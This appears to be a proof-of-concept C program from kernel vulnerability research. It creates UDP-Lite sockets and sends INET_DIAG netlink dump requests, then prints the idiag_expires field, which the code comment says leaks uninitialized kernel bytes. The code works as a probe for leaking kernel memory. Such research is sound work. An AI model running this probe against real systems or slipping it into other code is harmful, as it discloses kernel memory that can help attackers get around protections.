/*
 * probe-diag.c - safe probe for the INET_DIAG uninitialized field leak.
 *
 * Builds a SOCK_DIAG_BY_FAMILY dump request for UDP-Lite sockets with the
 * INET_DIAG_MEMINFO extension.  On this kernel the UDP dump path does not
 * write idiag_expires in struct inet_diag_msg.  The field stays as the old
 * bytes in the freshly allocated reply skb.  This probe only prints those
 * values; it does not trigger CVE-2026-98276 or any risky free.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <linux/inet_diag.h>
#include <linux/netlink.h>
#include <linux/sock_diag.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <unistd.h>

#ifndef IPPROTO_UDPLITE
#define IPPROTO_UDPLITE 136
#endif
#ifndef NETLINK_SOCK_DIAG
#define NETLINK_SOCK_DIAG 4
#endif
#ifndef SOCK_DIAG_BY_FAMILY
#define SOCK_DIAG_BY_FAMILY 20
#endif
#ifndef INET_DIAG_MEMINFO
#define INET_DIAG_MEMINFO 1
#endif

#define NSOCK 40
#define MAXOUT 24

static int make_udplite_bound(int *port_out)
{
	struct sockaddr_in sa;
	socklen_t sl = sizeof(sa);
	int fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDPLITE);

	if (fd < 0)
		return -1;
	memset(&sa, 0, sizeof(sa));
	sa.sin_family = AF_INET;
	sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	sa.sin_port = 0;
	if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
		close(fd);
		return -1;
	}
	memset(&sa, 0, sizeof(sa));
	if (getsockname(fd, (struct sockaddr *)&sa, &sl) != 0) {
		close(fd);
		return -1;
	}
	if (port_out)
		*port_out = ntohs(sa.sin_port);
	return fd;
}

static int diag_dump(int ext, int verbose)
{
	struct sockaddr_nl snl;
	struct nlmsghdr *nlh;
	struct inet_diag_req_v2 *req;
	unsigned char sbuf[256];
	unsigned char rbuf[16384];
	struct iovec iov;
	struct msghdr msg;
	struct timeval tv;
	int fd, rc, done = 0, msgs = 0, shown = 0;
	ssize_t n;

	fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_SOCK_DIAG);
	if (fd < 0) {
		printf("diag socket(): errno=%d (%s)\n", errno, strerror(errno));
		return -1;
	}
	memset(&snl, 0, sizeof(snl));
	snl.nl_family = AF_NETLINK;
	if (bind(fd, (struct sockaddr *)&snl, sizeof(snl)) != 0) {
		printf("diag bind(): errno=%d (%s)\n", errno, strerror(errno));
		close(fd);
		return -1;
	}
	tv.tv_sec = 2;
	tv.tv_usec = 0;
	(void)setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

	memset(sbuf, 0, sizeof(sbuf));
	nlh = (struct nlmsghdr *)sbuf;
	nlh->nlmsg_len = NLMSG_LENGTH(sizeof(struct inet_diag_req_v2));
	nlh->nlmsg_type = SOCK_DIAG_BY_FAMILY;
	nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_DUMP;
	nlh->nlmsg_seq = 0x1234;
	nlh->nlmsg_pid = 0;
	req = (struct inet_diag_req_v2 *)NLMSG_DATA(nlh);
	req->sdiag_family = AF_INET;
	req->sdiag_protocol = IPPROTO_UDPLITE;
	req->idiag_ext = (uint8_t)(ext ? (1u << (INET_DIAG_MEMINFO - 1)) : 0);
	req->idiag_states = 0xffffffffu;
	req->id.idiag_sport = 0;
	req->id.idiag_dport = 0;
	req->id.idiag_cookie[0] = 0xffffffffu;
	req->id.idiag_cookie[1] = 0xffffffffu;

	memset(&snl, 0, sizeof(snl));
	snl.nl_family = AF_NETLINK;
	n = sendto(fd, sbuf, nlh->nlmsg_len, 0,
		   (struct sockaddr *)&snl, sizeof(snl));
	if (n < 0) {
		printf("diag sendto(ext=%d): errno=%d (%s)\n",
		       ext, errno, strerror(errno));
		close(fd);
		return -1;
	}
	printf("diag sendto(ext=%d) sent %zd bytes; nlmsg_len=%u req=%zu msg=%zu\n",
	       ext, n, nlh->nlmsg_len, sizeof(struct inet_diag_req_v2),
	       sizeof(struct inet_diag_msg));

	for (rc = 0; rc < 8 && !done; rc++) {
		memset(&msg, 0, sizeof(msg));
		iov.iov_base = rbuf;
		iov.iov_len = sizeof(rbuf);
		msg.msg_name = &snl;
		msg.msg_namelen = sizeof(snl);
		msg.msg_iov = &iov;
		msg.msg_iovlen = 1;
		errno = 0;
		n = recvmsg(fd, &msg, 0);
		if (n < 0) {
			printf("diag recvmsg: n=%zd errno=%d (%s)\n",
			       n, errno, strerror(errno));
			break;
		}
		printf("diag recv chunk %zd bytes, flags=0x%x\n", n,
		       msg.msg_flags);
		for (struct nlmsghdr *h = (struct nlmsghdr *)rbuf;
		     NLMSG_OK(h, (unsigned int)n);
		     h = NLMSG_NEXT(h, n)) {
			if (h->nlmsg_type == NLMSG_DONE) {
				printf("  NLMSG_DONE len=%u\n", h->nlmsg_len);
				done = 1;
				break;
			}
			if (h->nlmsg_type == NLMSG_ERROR) {
				struct nlmsgerr *e =
					(struct nlmsgerr *)NLMSG_DATA(h);
				printf("  NLMSG_ERROR error=%d\n", e->error);
				done = 1;
				break;
			}
			if (h->nlmsg_type != SOCK_DIAG_BY_FAMILY) {
				printf("  type=%u len=%u\n",
				       h->nlmsg_type, h->nlmsg_len);
				continue;
			}
			if (h->nlmsg_len <
			    NLMSG_LENGTH(sizeof(struct inet_diag_msg))) {
				printf("  short diag msg len=%u\n", h->nlmsg_len);
				continue;
			}
			struct inet_diag_msg *d =
				(struct inet_diag_msg *)NLMSG_DATA(h);
			msgs++;
			if (shown < MAXOUT) {
				if (verbose || shown < 8) {
					printf("  diag[%d] len=%u fam=%u st=%u "
					       "sport=%u dport=%u expires=%08x "
					       "rq=%u wq=%u uid=%u ino=%u\n",
					       msgs, h->nlmsg_len,
					       d->idiag_family, d->idiag_state,
					       ntohs(d->id.idiag_sport),
					       ntohs(d->id.idiag_dport),
					       d->idiag_expires,
					       d->idiag_rqueue, d->idiag_wqueue,
					       d->idiag_uid, d->idiag_inode);
				}
				shown++;
			}
		}
	}
	printf("diag ext=%d: got %d diag messages, done=%d\n", ext, msgs, done);
	close(fd);
	return msgs;
}

int main(int argc, char **argv)
{
	int fds[NSOCK], i, nfds = 0, ok = 0;
	int verbose = argc > 1;

	setvbuf(stdout, NULL, _IONBF, 0);
	printf("safe INET_DIAG uninitialized-field probe\n");
	printf("sizeof inet_diag_req_v2=%zu inet_diag_msg=%zu\n",
	       sizeof(struct inet_diag_req_v2), sizeof(struct inet_diag_msg));

	for (i = 0; i < NSOCK; i++) {
		int port = 0;
		int fd = make_udplite_bound(&port);
		if (fd < 0) {
			printf("udplite socket/bind failed at %d: errno=%d (%s)\n",
			       i, errno, strerror(errno));
			break;
		}
		fds[nfds++] = fd;
		ok++;
	}
	printf("created %d bound UDP-Lite sockets\n", ok);
	if (ok == 0) {
		printf("no UDP-Lite sockets; stopping\n");
		return 2;
	}

	(void)diag_dump(0, 0);
	(void)diag_dump(1, 0);
	(void)diag_dump(1, verbose);

	for (i = 0; i < nfds; i++)
		close(fds[i]);
	return 0;
}
